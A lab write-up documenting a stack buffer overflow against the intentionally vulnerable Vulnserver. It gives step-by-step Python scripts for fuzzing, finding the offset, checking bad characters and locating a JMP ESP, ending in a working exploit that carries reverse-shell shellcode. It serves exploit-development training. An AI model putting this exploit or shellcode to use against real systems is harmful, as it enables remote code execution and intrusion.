# Vulnserver Buffer Overflow — CTF Write-up

## Overview

This write-up documents a complete stack-based buffer overflow exploit against Vulnserver, an intentionally vulnerable TCP server. The exploitation process follows the standard Windows exploit development methodology: fuzzing, crash confirmation, offset determination, bad character analysis, JMP ESP discovery, and final exploit delivery.

All steps were performed against Vulnserver running on Windows 7 at `172.16.19.132:9999` using Immunity Debugger with the mona.py plugin.

---

## 1. Environment Setup

- **Target:** Vulnserver on Windows 7 (SP1)
- **Target IP:** `172.16.19.132`
- **Target Port:** `9999`
- **Debugger:** Immunity Debugger + mona.py plugin
- **Attacker:** Python 3, SPIKE `generic_send_tcp`

---

## 2. Command Fuzzing with SPIKE

The first phase used SPIKE to fuzz Vulnserver's available commands and identify which one contains the vulnerability.

**SPIKE scripts used:**
- `trun.spk` — fuzzes the `TRUN` command
- `stats.spk` — fuzzes the `STATS` command

The `generic_send_tcp` tool was used to send each SPIKE script to the target. The `TRUN` command caused the server to crash, confirming it as the vulnerable vector.

**Command used:**
```bash
generic_send_tcp -r 172.16.19.132 -p 9999 -s ./trun.spk
```

---

## 3. Crash Confirmation (`1.py`)

Sent an increasing-length buffer to the `TRUN /.:/` command to reproduce the crash and confirm EIP overwrite.

**`1.py`:**
```python
#!/usr/bin/env python3

import socket
import time

HOST = "172.16.19.132"
PORT = 9999

buffer_size = 100

while True:
    buffer = b"A" * buffer_size

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)

        print(f"[*] Connecting with {buffer_size} bytes...")

        s.connect((HOST, PORT))
        s.sendall(b"TRUN /.:/" + buffer)

        print(f"[+] Sent {buffer_size} bytes")

        time.sleep(2)
        s.close()

        buffer_size += 100

    except ConnectionRefusedError:
        print(f"\n[!] Target is no longer accepting connections.")
        print(f"[!] Crash likely occurred around {buffer_size} bytes.")
        break

    except (ConnectionResetError, BrokenPipeError, socket.timeout) as e:
        print(f"\n[!] Connection lost at {buffer_size} bytes: {e}")
        print("[!] Check vulnserver/debugger.")
        break

    except Exception as e:
        print(f"\n[!] Error at {buffer_size} bytes: {e}")
        break
```

The script sent buffers starting at 100 bytes and incrementing by 100 each iteration. The connection was refused once the buffer exceeded the crash threshold, confirming the `TRUN` command overwrites the instruction pointer.

---

## 4. Finding the EIP Offset (`2.py`, `3.py`)

Determined the exact byte offset where EIP is overwritten.

**`3.py`:**
```python
#!/usr/bin/env python3
import sys
import socket

HOST = "172.16.19.132"
PORT = 9999

offset = b"A"*2003 + b"B"*4

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"TRUN /.:/" + offset)
    s.close()

except Exception:
    print("Error connecting to server")
    sys.exit()
```

After crashing the server with 2003 'A' bytes followed by 4 'B' bytes, Immunity Debugger showed that EIP contained `0x42424242` (the bytes 'B'). This confirmed the exact offset is **2003 bytes** — the first 2003 bytes fill the stack, and bytes 2004-2007 overwrite EIP.

---

## 5. Bad Character Analysis (`4_bad_chars.py`)

Sent the full byte range (`\x01`–`\xff`) to identify any characters that get filtered or terminate the buffer early.

**`4_bad_chars.py`:**
```python
#!/usr/bin/env python3
import sys
import socket

HOST = "172.16.19.132"
PORT = 9999

bad_chars = (
    b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f"
    b"\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f"
    b"\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f"
    b"\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f"
    b"\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f"
    b"\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f"
    b"\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f"
    b"\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f"
    b"\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f"
    b"\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f"
    b"\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf"
    b"\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf"
    b"\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf"
    b"\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf"
    b"\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xeb\xec\xed\xee\xef"
    b"\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff"
)

offset = b"A"*2003 + b"B"*4 + bad_chars

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"TRUN /.:/" + offset)
    s.close()

except Exception:
    print("Error connecting to server")
    sys.exit()
```

No bad characters were detected in the `\x01`–`\xff` range — all bytes passed through the Vulnserver buffer handler. The exploit can proceed assuming only the null byte (`\x00`) is filtered.

---

## 6. Finding a JMP ESP (`5.py`, mona.py)

Located a reliable `JMP ESP` instruction in a module without ASLR or SafeSEH protections.

**`5.py`:**
```python
#!/usr/bin/env python3
import sys
import socket

HOST = "172.16.19.132"
PORT = 9999

# 0x625011af

offset = b"A"*2003 + b"\xaf\x11\x50\x62"

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"TRUN /.:/" + offset)
    s.close()

except Exception:
    print("Error connecting to server")
    sys.exit()
```

Using `!mona modules` in Immunity Debugger, `essfunc.dll` was identified as a module without memory protections. Then `!mona find -s "\xff\xe4"` located the `JMP ESP` at address `0x625011af` within `essfunc.dll`. This address will redirect execution to the shellcode located on the stack.

---

## 7. Final Exploit (`6_exploit.py`)

Combined all components — offset, JMP ESP address, NOP sled, and shellcode — into the final payload.

**`6_exploit.py`:**
```python
#!/usr/bin/env python3
import sys
import socket

HOST = "172.16.19.132"
PORT = 9999

# 0x625011af

executable_code= (
b"\xbe\x7c\x9a\xdc\x97\xda\xc7\xd9\x74\x24\xf4\x5d\x33\xc9"
b"\xb1\x52\x31\x75\x12\x83\xed\xfc\x03\x09\x94\x3e\x62\x0d"
b"\x40\x3c\x8d\xed\x91\x21\x07\x08\xa0\x61\x73\x59\x93\x51"
b"\xf7\x0f\x18\x19\x55\xbb\xab\x6f\x72\xcc\x1c\xc5\xa4\xe3"
b"\x9d\x76\x94\x62\x1e\x85\xc9\x44\x1f\x46\x1c\x85\x58\xbb"
b"\xed\xd7\x31\xb7\x40\xc7\x36\x8d\x58\x6c\x04\x03\xd9\x91"
b"\xdd\x22\xc8\x04\x55\x7d\xca\xa7\xba\xf5\x43\xbf\xdf\x30"
b"\x1d\x34\x2b\xce\x9c\x9c\x65\x2f\x32\xe1\x49\xc2\x4a\x26"
b"\x6d\x3d\x39\x5e\x8d\xc0\x3a\xa5\xef\x1e\xce\x3d\x57\xd4"
b"\x68\x99\x69\x39\xee\x6a\x65\xf6\x64\x34\x6a\x09\xa8\x4f"
b"\x96\x82\x4f\x9f\x1e\xd0\x6b\x3b\x7a\x82\x12\x1a\x26\x65"
b"\x2a\x7c\x89\xda\x8e\xf7\x24\x0e\xa3\x5a\x21\xe3\x8e\x64"
b"\xb1\x6b\x98\x17\x83\x34\x32\xbf\xaf\xbd\x9c\x38\xcf\x97"
b"\x59\xd6\x2e\x18\x9a\xff\xf4\x4c\xca\x97\xdd\xec\x81\x67"
b"\xe1\x38\x05\x37\x4d\x93\xe6\xe7\x2d\x43\x8f\xed\xa1\xbc"
b"\xaf\x0e\x68\xd5\x5a\xf5\xfb\x76\x8a\xe6\xfa\xee\xa9\x08"
b"\xec\xb2\x24\xee\x64\x5b\x61\xb9\x10\xc2\x28\x31\x80\x0b"
b"\xe7\x3c\x82\x80\x04\xc1\x4d\x61\x60\xd1\x3a\x81\x3f\x8b"
b"\xed\x9e\x95\xa3\x72\x0c\x72\x33\xfc\x2d\x2d\x64\xa9\x80"
b"\x24\xe0\x47\xba\x9e\x16\x9a\x5a\xd8\x92\x41\x9f\xe7\x1b"
b"\x07\x9b\xc3\x0b\xd1\x24\x48\x7f\x8d\x72\x06\x29\x6b\x2d"
b"\xe8\x83\x25\x82\xa2\x43\xb3\xe8\x74\x15\xbc\x24\x03\xf9"
b"\x0d\x91\x52\x06\xa1\x75\x53\x7f\xdf\xe5\x9c\xaa\x5b\x7e"
b"\xb9\x65\x6c\xe9\x98\x10\x31\x77\x1b\xcf\x76\x8e\x98\xe5"
b"\x06\x75\x80\x8c\x03\x31\x06\x7d\x7e\x2a\xe3\x81\x2d\x4b"
b"\x26"
)

knobs = b"\x90" * 32

payload = b"A"*2003 + b"\xaf\x11\x50\x62" + knobs + executable_code

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    s.sendall(b"TRUN /.:/" + payload)
    s.close()

except Exception:
    print("Error connecting to server")
    sys.exit()
```

**Payload structure:**
- `b"A"*2003` — fills the stack buffer up to EIP
- `b"\xaf\x11\x50\x62"` — JMP ESP in little-endian (overwrites EIP)
- `b"\x90"*32` — NOP sled to slide into shellcode
- `executable_code` — msfvenom-generated `windows/shell_reverse_tcp` shellcode

The return address `0x625011af` points to a `JMP ESP` instruction, which transfers execution to the NOP sled, which slides into the shellcode, achieving remote code execution.

---

## 8. Result — Reverse Shell

After running `6_exploit.py`, a reverse shell was obtained as the user running Vulnserver. The payload successfully:

1. Sent 2003 'A' bytes to fill the buffer
2. Overwrote EIP with `0x625011af` (JMP ESP from `essfunc.dll`)
3. A 32-byte NOP sled provided margin for address alignment
4. msfvenom shellcode executed, establishing an outbound reverse connection

**Screenshots from the exploit:**

![EIP overwritten with 0x42424242](./swappy-20261006_183928.png)
*Figure 1: EIP overwritten with 0x42424242 during crash confirmation*

![Bad character comparison in the stack dump](./swappy-20261006_185444.png)
*Figure 2: Bad character comparison in the stack dump*

![Shell obtained after running 6_exploit.py](./swappy-20261006_191405.png)
*Figure 3: Shell obtained after running 6_exploit.py*

---

## 9. Repository Contents

| File | Purpose |
|---|---|
| `generic_send_tcp` | SPIKE fuzzing binary used for initial command fuzzing |
| `trun.spk` | SPIKE script for TRUN command fuzzing |
| `stats.spk` | SPIKE script for STATS command fuzzing |
| `1.py` | Crash reproduction — increasing buffer sizes |
| `2.py` | SPIKE cyclic pattern (not used directly, offset verified via 3.py) |
| `3.py` | EIP offset determination — `b"A"*2003 + b"B"*4` |
| `4_bad_chars.py` | Bad character identification — full byte range |
| `5.py` | JMP ESP discovery — `0x625011af` in `essfunc.dll` |
| `6_exploit.py` | Final working exploit — full payload delivery |
| `mona.py` | Corelan's Immunity Debugger plugin |

---

## 10. References

- [Vulnserver (stephenbradshaw/vulnserver)](https://github.com/stephenbradshaw/vulnserver)
- [Corelan Team — Exploit writing tutorials](https://www.corelan.be/index.php/articles/)
- [Mona.py — Immunity Debugger plugin](https://github.com/corelanc0d3r/mona)